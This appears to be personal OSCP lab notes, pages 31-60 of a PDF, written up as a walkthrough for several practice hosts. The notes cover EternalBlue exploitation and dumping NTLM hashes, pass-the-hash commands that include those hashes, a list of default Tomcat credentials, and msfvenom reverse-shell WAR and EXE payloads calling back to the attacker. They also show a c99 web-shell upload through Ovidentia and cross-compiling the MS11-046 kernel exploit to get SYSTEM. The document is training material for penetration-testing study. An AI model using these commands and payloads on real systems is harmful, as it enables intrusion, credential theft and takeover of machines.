# OSCP PWK Labs - pages 31-60 (10.11.1.73)

> Split from `A2.PWKLabs.pdf`
> Category: `labs`
> Pages: 31-60

## Page 31

139/tcp open netbios-ssn Microsoft Windows netbios-ssn
389/tcp open ldap        Microsoft Windows Active Directory LDAP (Domain: thinc.local, Site:
Default-First-Site-Name)
445/tcp open microsoft-ds Windows Server 2008 R2 Standard 7601 Service Pack 1 microsoft-ds
(workgroup: THINC)
464/tcp open kpasswd5?
593/tcp open ncacn_http Microsoft Windows RPC over HTTP 1.0
636/tcp open tcpwrapped
3268/tcp open ldap       Microsoft Windows Active Directory LDAP (Domain: thinc.local, Site:
Default-First-Site-Name)
3269/tcp open tcpwrapped
3389/tcp open ms-wbt-server Microsoft Terminal Service
| ssl-cert: Subject: commonName=master.thinc.local
| Not valid before: 2013-12-27T07:37:00
|_Not valid after: 2014-06-28T07:37:00
|_ssl-date: 2013-12-28T07:37:36+00:00; -4y145d07h04m46s from scanner time.
49152/tcp open msrpc       Microsoft Windows RPC
49153/tcp open msrpc       Microsoft Windows RPC
49154/tcp open msrpc       Microsoft Windows RPC
49155/tcp open msrpc       Microsoft Windows RPC
49157/tcp open ncacn_http Microsoft Windows RPC over HTTP 1.0
49158/tcp open msrpc       Microsoft Windows RPC
49175/tcp open msrpc       Microsoft Windows RPC
MAC Address: 00:50:56:89:30:4E (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.60%E=4%D=5/22%OT=21%CT=1%CU=36433%PV=Y%DS=1%DC=D%G=Y%M=005056%T
OS:M=5B042CC6%P=x86_64-pc-linux-gnu)SEQ(SP=107%GCD=1%ISR=10D%TI=I%II=I%SS=S
OS:%TS=7)SEQ(SP=107%GCD=1%ISR=10D%TI=I%TS=7)OPS(O1=M529NW8ST11%O2=M529NW8ST
OS:11%O3=M529NW8NNT11%O4=M529NW8ST11%O5=M529NW8ST11%O6=M529ST11)WIN(W1=2
000
OS:%W2=2000%W3=2000%W4=2000%W5=2000%W6=2000)ECN(R=Y%DF=Y%T=80%W=2000%O=M
529
OS:NW8NNS%CC=N%Q=)T1(R=Y%DF=Y%T=80%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R
OS:=N)T5(R=Y%DF=Y%T=80%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=N)T7(R=N)U1(R=Y%DF
OS:=N%T=80%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=80
OS:%CD=Z)


Network Distance: 1 hop

## Page 32

Service Info: Host: MASTER; OS: Windows; CPE: cpe:/o:microsoft:windows


Host script results:
|_clock-skew: mean: -1606d07h04m46s, deviation: 0s, median: -1606d07h04m46s
|_nbstat: NetBIOS name: MASTER, NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:89:30:4e
(VMware)
| smb-os-discovery:
| OS: Windows Server 2008 R2 Standard 7601 Service Pack 1 (Windows Server 2008 R2 Standard
6.1)
| OS CPE: cpe:/o:microsoft:windows_server_2008::sp1
| Computer name: master
| NetBIOS computer name: MASTER\x00
| Domain name: thinc.local
| Forest name: thinc.local
| FQDN: master.thinc.local
|_ System time: 2013-12-27T23:37:35-08:00
| smb-security-mode:
| account_used: guest
| authentication_level: user
| challenge_response: supported
|_ message_signing: required
| smb2-security-mode:
| 2.02:
|_ Message signing enabled and required
| smb2-time:
| date: 2013-12-28 07:37:35
|_ start_date: 2014-01-14 08:30:54




//Nmap showing MASTER being vuln to smb

## Page 33

After searching I came across Eternal blue the module existed in metasploit.

## Page 34

The exploit gave me Root no need for privilege escalation.

type proof.txt
e3622ae818a19d0648d60092afa46822

## Page 35

Grabbing the hashes



Administrator:500:aad3b435b51404eeaad3b435b51404ee:0598acedc0122622ad85afc9e66d329e
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:bca55919186bf4443840164612ce9f77
kevin:1106:aad3b435b51404eeaad3b435b51404ee:aef3d57f355a02297fc386630a01449e
robert:1110:aad3b435b51404eeaad3b435b51404ee:0d3f32016ee8a42ba768d558875d57e5

## Page 36

MASTER$:1000:aad3b435b51404eeaad3b435b51404ee:e92acc3528ba4fac12ac0beed5f1711b
SLAVE$:1103:aad3b435b51404eeaad3b435b51404ee:789cf984d53d9616fca933d37e974209
OBSERVER$:1111:aad3b435b51404eeaad3b435b51404ee:d60552ce7c9dc4fabdf0ba4e5fc46f69



Use psexec against the hash above against the observer and the slave

https://www.offensive-security.com/metasploit-unleashed/psexec-pass-hash/



pth-winexe -U admin/hash:has //192.168.0.101 cmd


xfreerdp /u:admin /d:win7 /pth:hash:hash /v:192.168.1.101

https://www.toshellandback.com/2017/02/11/psexec/




//pass the hash observer


xfreerdp /u:Administrator /d:win7
/pth:aad3b435b51404eeaad3b435b51404ee:0598acedc0122622ad85afc9e66d329e /v:10.11.1.218




has SMB on


//pass the hash slave




xfreerdp /u:Administrator /d:win7
/pth:aad3b435b51404eeaad3b435b51404ee:0598acedc0122622ad85afc9e66d329e /v:10.11.1.221




10.11.1.209
23 May 2018
14:01


The Nmap results of the machine showed Apache Tomcat running on 8080.

## Page 37

http://10.11.1.209:8080/manager/serverinfo




https://github.com/psmiraglia/ctf/blob/master/kevgir/001-tomcat.md

After running Dirb to find possible directories noticed this :

http://10.11.1.209:8080/manager/serverinfo

## Page 38

Which required a password which was easily brute forced using metasploit
module tomcat_mgr_login

The username : tomcat password : tomcat

## Page 39

After login there is a upload function to upload WAR files. The upload function
only accept "WAR" file type. The use of burp suit was used to intercept the
traffic and change the file format from shell.php;.war -- > shell.php but it
would do server side checking and not permit the file upload.

After some googling I managed to find a metasploit module called "tomecat
_mgr_upload"
Which got me root, however I did want to try another method.

## Page 40

I used msfvenom to create a java reverse shell but within the java there is a file
which is used to execute it!
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.7 LPORT=1337 -f war
> shell.war


Jar -vxf <shellnee.war>

Then we browsed to the location of the jar file

## Page 41

WE can see that the shell connected back and we were root and grabbed the
proof

## Page 42

https://netsec.ws/?p=331
http://securitypadawan.blogspot.co.uk/2011/11/attacking-metasploitable-
tomcat-this-is.html




jerry
02 July 2018
17:10


The host is running tom cat . Remmeber it is always username :tomcat



Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT    STATE SERVICE REASON         VERSION




8080/tcp open http syn-ack ttl 127 Apache Tomcat/Coyote JSP engine 1.1
|_http-favicon: Apache Tomcat
| http-methods:
|_ Supported Methods: GET HEAD POST OPTIONS

## Page 43

|_http-open-proxy: Proxy might be redirecting requests
|_http-server-header: Apache-Coyote/1.1
|_http-title: Apache Tomcat/7.0.88




GET /manager/html HTTP/1.1
Host: 10.10.10.95:8080
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:52.0) Gecko/20100101 Firefox/52.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: http://10.10.10.95:8080/
Connection: close
Upgrade-Insecure-Requests: 1
Authorization: Basic YWRtaW46YWRtaW4=




The password was on the main page : s3cret




admin:
admin:Password1
admin:admin
admin:j5Brn9
admin:password
admin:password1
admin:tomcat
both:tomcat
role1:role1
role1:tomcat
role:changethis
root:Password1
root:changethis
root:password
root:password1

## Page 44

root:r00t
root:root
root:toor
tomcat:
tomcat:Password1
tomcat:admin
tomcat:changethis
tomcat:password
tomcat:password1
tomcat:tomcat

Using the password s3cret with username tomcat

Logged in and uploaded a war file which was unpacked then accessed via browsere



msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.7 LPORT=1337 -f war > shell.war
Payload size: 1086 bytes
Final size of war file: 1086 bytes


root@kali:~/Documents/HTB# ls
runme.war shell.war
root@kali:~/Documents/HTB# jar -vxf shell.war
 created: WEB-INF/
inflated: WEB-INF/web.xml
inflated: asvbdhzil.jsp

## Page 45

10.11.1.73 -gemma
16 April 2018
17:25


IP : 10.11.1..73
//NMAP


 is up (0.15s latency).
Not shown: 981 filtered ports
PORT STATE SERVICE VERSION
135/tcp open msrpc        Microsoft Windows RPC
139/tcp open netbios-ssn Microsoft Windows netbios-ssn
445/tcp open microsoft-ds Microsoft Windows 7 - 10 microsoft-ds
(workgroup: WORKGROUP)
554/tcp open rtsp?
1100/tcp open rmiregistry Java RMI
2869/tcp open http       Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
3306/tcp open mysql?
3389/tcp open tcpwrapped
5357/tcp open http       Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
5800/tcp open vnc-http TightVNC (user: gamma; VNC TCP port: 5900)
5900/tcp open vnc        VNC (protocol 3.8)
8080/tcp open http       Apache httpd 2.4.9 ((Win32) PHP/5.5.12)
10243/tcp open http       Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
49152/tcp open msrpc       Microsoft Windows RPC
49153/tcp open msrpc       Microsoft Windows RPC
49154/tcp open msrpc       Microsoft Windows RPC
49155/tcp open msrpc       Microsoft Windows RPC
49156/tcp open msrpc       Microsoft Windows RPC
49157/tcp open rmiregistry Java RMI
MAC Address: 00:50:56:89:56:CB (VMware)
Service Info: Host: GAMMA; OS: Windows; CPE: cpe:/o:microsoft:windows

Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at
https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 477.42 seconds
      Raw packets sent: 3148 (138.496KB) | Rcvd: 76 (6.576KB)

## Page 46

root@kali:~/Desktop#




The default logins are :
Username : admin@admin.bab
password = 012345678



From <http://en.ovidentia.org/index.php?tg=posts&flat=1&forum=7&thread=219&pos=>


Go to the upload function :

http://10.11.1.73:8080/php/index.php?tg=addons&idx=upload

Once logged in:
the files are uploaded to by default : C:\wamp\www\PHP


But I had to change the file size from zero to 100 so we can upload a backdoor


Changed the path to : C:\wamp\www\PHP\fileManager\collectives\tmp

## Page 47

/upload/fileManager/


Even though the upload failed but it will cache it and accessed the cached
which is a the "tmp" and managed to run it, this would not be possible if we
didn't change the path of the upload in the settings under the "sites

## Page 48

Because we can access the filemanager but cannot upload to \filemanager so
we need to create directories so we can access them.
It is kind of weird but after PHP/filemanager/collectives/tmp/tmp
The second "tmp" is for when the files are cached


The folder LFI access ;
http://10.11.1.73:8080/php/filemanager/
Then we create more directories




so i was able to create a folder in the file manager i will try to upload files to it .



//backdoor

## Page 49

#Created EXE reverse shell#

## Page 50

root@kali:~/Dropbox/OSCP/exploits# msfvenom -p
windows/shell_reverse_tcp LHOST=10.11.0.72 LPORT=1234 -f exe -o
windowsinline1234.exe
 root@kali:~/Dropbox/OSCP/exploits# msfvenom -p
windows/meterpreter/shell_reverse_tcp LHOST=10.11.0.72 LPORT=1234 -f exe
-o windowsinline1234-meter.exe


#Uploaded EXE through add/remove upload function #


if didn't work but it will still cache it which then we used c99.php to call the file
:) and it worked


change the file upload location and files :


site ->ovidentia - > file upload


it will work without any issues :)


the current 99 :


to get the exe reverse shell :


msfvenom -p windows/shell_reverse_tcp LHOST=10.11.0.72 LPORT=1234 -f
exe -o windowsinline1234-new.exe


then execute it via the link below :


http://10.11.1.73:8080/php/index.php?tg=addons&idx=upload
access it :


http://10.11.1.73:8080/php/filemanager/collectives/DG0/test/fileManager/col
lectives/DG0/tmp

## Page 51

we currently have SQL , refective and stored xxs == what damage we can do ?




the ports




port




Enumerating the windows machine :


o

Host Name:              GAMMA
OS Name:               Microsoft Windows 7 Professional
OS Version:            6.1.7601 Service Pack 1 Build 7601
OS Manufacturer:           Microsoft Corporation
OS Configuration:         Standalone Workstation
OS Build Type:          Multiprocessor Free
Registered Owner:          admin
Registered Organization:
Product ID:            00371-OEM-8992671-00407
Original Install Date: 12/31/2014, 5:50:35 AM
System Boot Time:          4/16/2018, 11:31:14 AM
System Manufacturer:         VMware, Inc.
System Model:            VMware Virtual Platform
System Type:            X86-based PC
Processor(s):          1 Processor(s) Installed.
                 [01]: x64 Family 6 Model 44 Stepping 2 GenuineIntel ~3458 Mhz

## Page 52

BIOS Version:          Phoenix Technologies LTD 6.00, 10/22/2013
Windows Directory:          C:\Windows
System Directory:         C:\Windows\system32
Boot Device:           \Device\HarddiskVolume1
System Locale:           en-us;English (United States)
Input Locale:         en-us;English (United States)
Time Zone:            (UTC-08:00) Pacific Time (US & Canada)
Total Physical Memory: 1,024 MB
Available Physical Memory: 438 MB
Virtual Memory: Max Size: 2,048 MB
Virtual Memory: Available: 572 MB
Virtual Memory: In Use: 1,476 MB
Page File Location(s): C:\pagefile.sys
Domain:             WORKGROUP
Logon Server:           \\GAMMA
Hotfix(s):         4 Hotfix(s) Installed.
               [01]: KB2534111
               [02]: KB3045171
               [03]: KB3124280
               [04]: KB976902
Network Card(s):          1 NIC(s) Installed.
               [01]: Intel(R) PRO/1000 MT Network Connection
                   Connection Name: Local Area Connection
                   DHCP Enabled: No
                   IP address(es)
                   [01]: 10.11.1.73

c:\wamp>hostname
hostname
gamma




accesschk.exe /accepteula -uwcqv "Authenticated Users" *


accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs “Authenticated Users” c:\

## Page 53

//weak service permissions

accesschk.exe –uwcqv *


possible exploits:

php 5.5.12
apache2.4.9
mysql 5.6.17
phpmyadmin

i686-w64-mingw32-gcc MS11-046.c -o MS11-046.exe -lws2_32

non of the exploits worked i am going to try : Icacls



NS :

What netstat and running programs there are ?

If powershell in installl do "powerup" or check powerver up is a rootkit in
powersploit toolkit
https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/Power
Up.ps1
Look at the programe files on the machine!

So I have run the below metasploit scripts and non of them seem to work but
goo for later on (lazy ways)



meterpreter > run post/multi/recon/local_exploit_suggester


[*] 10.11.1.73 - Collecting local exploits for x86/windows...
[*] 10.11.1.73 - 38 exploit checks are being tried...

## Page 54

[+] 10.11.1.73 - exploit/windows/local/ikeext_service: The target appears to be
vulnerable.
[+] 10.11.1.73 - exploit/windows/local/ms10_015_kitrap0d: The target service
is running, but could not be validated.
[+] 10.11.1.73 - exploit/windows/local/ms10_092_schelevator: The target
appears to be vulnerable.
[+] 10.11.1.73 - exploit/windows/local/ms14_058_track_popup_menu: The
target appears to be vulnerable.
[+] 10.11.1.73 - exploit/windows/local/ms15_004_tswbproxy: The target
service is running, but could not be validated.
[+] 10.11.1.73 - exploit/windows/local/ms15_051_client_copy_image: The
target appears to be vulnerable.
[+] 10.11.1.73 - exploit/windows/local/ms16_016_webdav: The target service
is running, but could not be validated.
[+] 10.11.1.73 -
exploit/windows/local/ms16_032_secondary_logon_handle_privesc: The
target service is running, but could not be validated.
meterpreter > run post/multi/recon/local_exploit_suggester
SHOWDESCRIPTION=true


[*] 10.11.1.73 - Collecting local exploits for x86/windows...
[*] 10.11.1.73 - 38 exploit checks are being tried...




The exploit worked which targets :

meterpreter > pwd
C:\wamp\www\PHP\fileManager\collectives\tmp
meterpreter > upload /root/Downloads/MS11_46_k8.exe
[*] uploading : /root/Downloads/MS11_46_k8.exe -> MS11_46_k8.exe
[*] uploaded : /root/Downloads/MS11_46_k8.exe -> MS11_46_k8.exe

## Page 55

meterpreter > upload /root/Downloads/MS11_46.exe
[-] Error running command upload: Errno::ENOENT No such file or directory @
rb_file_s_stat - /root/Downloads/MS11_46.exe
meterpreter > upload /root/Downloads/ms11-046.exe
[*] uploading : /root/Downloads/ms11-046.exe -> ms11-046.exe
[-] Error running command upload: Rex::TimeoutError Operation timed out.
meterpreter > upload /root/Downloads/ms11-046.exe
[*] uploading : /root/Downloads/ms11-046.exe -> ms11-046.exe
[*] uploaded : /root/Downloads/ms11-046.exe -> ms11-046.exe
meterpreter > shell
Process 296 created.
Channel 6 created.


Non above worked!


We need to google better so the machine is windows 7 sp1 x86 google that
and try all of the exploits,
The exploit that worked is the afd.sys MS11-046
But we need to google for the exe file instead of trying to compile it our self ,
the below links :

https://github.com/SecWiki/windows-kernel-exploits
List of complied exploits : https://github.com/AusJock/Privilege-
Escalation/tree/master/Windows



The cross compiling worked! So did the github make sure you use the correct
one " ms11-046.exe"



So there is bunch of exploits running around that is for windows sp1 , this is a
simple exploit but I didn't manage to get it coz I thought you couldn't cross
compile stuff but I managed to find an "exe" and also cross compile function .

## Page 56

//cross compile
root@kali:~/Downloads# i686-w64-mingw32-gcc 40564.c -lws2_32 -o
40564.exe
The above .c code was from the : https://www.exploit-
db.com/exploits/40564/




//SMB to copy files


C:\tmp>copy \\10.11.0.162\ROPNOP\40564.exe
copy \\10.11.0.162\ROPNOP\40564.exe
    1 file(s) copied.

C:\tmp>40564.exe
40564.exe

c:\Windows\System32>whoami
whoami
nt authority\system




C:\wamp\www\PHP\fileManager\collectives\tmp>40564.exe
40564.exe
c:\Windows\System32>whoami

## Page 57

whoami
nt authority\system
c:\Windows\System32>
c:\Windows\System32>whoami
whoami
nt authority\system

## Page 58

Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation. All rights reserved.


C:\wamp\www\PHP\fileManager\collectives\tmp>
C:\wamp\www\PHP\fileManager\collectives\tmp>
C:\wamp\www\PHP\fileManager\collectives\tmp>dir
Volume in drive C has no label.
Volume Serial Number is 4AA5-A4A6


Directory of C:\wamp\www\PHP\fileManager\collectives\tmp


04/17/2018 04:55 AM <DIR>             .
04/17/2018 04:55 AM <DIR>             ..
04/17/2018 04:16 AM          665,712 3vpji9mkiljr36kgrvs7h05e21_c99.php
04/17/2018 04:16 AM          73,802 3vpji9mkiljr36kgrvs7h05e21_shell-
4444.exe
04/17/2018 04:56 AM          112,815 ms11-046.exe
04/17/2018 04:55 AM          172,131 MS11_46_k8.exe
04/17/2018 04:42 AM               0 windows-privesc-check2.exe
        5 File(s)   1,024,460 bytes
        2 Dir(s) 1,443,676,160 bytes free


C:\wamp\www\PHP\fileManager\collectives\tmp>MS11_46_k8.exe
MS11_46_k8.exe
[>] ms11-046 Exploit
[*] Token system command
[*] command add user k8team k8team


C:\wamp\www\PHP\fileManager\collectives\tmp>ms11-046.exe
ms11-046.exe


c:\Windows\System32>id

## Page 59

id
'id' is not recognized as an internal or external command,
operable program or batch file.


c:\Windows\System32>getuid
getuid
'getuid' is not recognized as an internal or external command,
operable program or batch file.


c:\Windows\System32>whoami
whoami
nt authority\system


c:\Windows\System32>dir


Directory of c:\Users\admin\Desktop


05/06/2016 05:10 AM <DIR>             .
05/06/2016 05:10 AM <DIR>             ..
05/06/2016 05:10 AM               35 proof.txt
05/05/2016 07:49 AM            589 WampServer.lnk
         2 File(s)     624 bytes
         2 Dir(s) 1,443,131,392 bytes free


c:\Users\admin\Desktop>type proof.txt
type proof.txt
e18a24030ad7c23250b41c2fd257c71e


c:\Users\admin\Desktop>whoami
whoami
nt authority\system

## Page 60

c:\Users\admin\Desktop>




Check the exploit list here :

https://github.com/SecWiki/windows-kernel-exploits
List of complied exploits : https://github.com/AusJock/Privilege-
Escalation/tree/master/Windows




Also there is a git hub which has a lot of exploits that we can use if needed by
for the future :)


https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS11-046
https://github.com/SecWiki/windows-kernel-exploits/

I have learnt to enumerate and look at the most common exploits and use
linux to compile stuff.
The other thing is that use of c99.php to try and upload backdoor and then
upload other stuff to it, or execute commands :)




Pentesting scope
29 January 2018
16:38


  1. How many web applications are being assessed?
  2. How many login systems are being assessed?
